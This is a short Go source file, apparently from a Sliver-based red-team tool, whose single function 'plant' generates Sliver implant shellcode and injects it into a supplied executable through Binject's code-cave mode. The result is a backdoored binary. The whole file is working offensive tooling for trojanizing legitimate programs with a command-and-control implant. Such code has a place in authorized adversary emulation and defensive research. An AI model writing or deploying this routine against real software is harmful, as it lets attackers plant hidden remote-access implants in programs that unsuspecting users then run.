package rpc

import (
	"os"
	"github.com/Binject/binjection/bj"
	"github.com/bishopfox/sliver/server/generate"
)

func plant(host []byte, name string) ([]byte, error) {
	path, err := generate.SliverShellcode(name, nil, nil, nil)
	if err != nil {
		return nil, err
	}
	code, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	return bj.Binject(host, code, &bj.BinjectConfig{CodeCaveMode: true})
}
